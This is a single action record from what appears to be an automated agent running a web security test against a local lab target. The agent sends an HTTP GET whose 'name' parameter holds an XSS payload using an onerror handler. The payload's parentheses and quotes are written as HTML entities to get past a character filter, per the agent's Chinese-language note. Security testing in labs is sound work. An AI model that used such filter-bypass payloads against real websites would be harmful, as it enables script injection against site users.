# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, 验证HTML实体编码是否绕过字符过滤并成功反射","directly_call_identifier":"test_html_entity_bypass","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"GET","query-params":"name=x onerror=alert\u0026#x28;\u0026#x27;XSS\u0026#x27;\u0026#x29;","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32866/page"},"next_movements":[{"content":"使用HTML实体编码绕过括号和引号过滤测试 x onerror=alert\u0026#x28;\u0026#x27;XSS\u0026#x27;\u0026#x29;","id":"test_html_entity_bypass","op":"doing"}]}
```

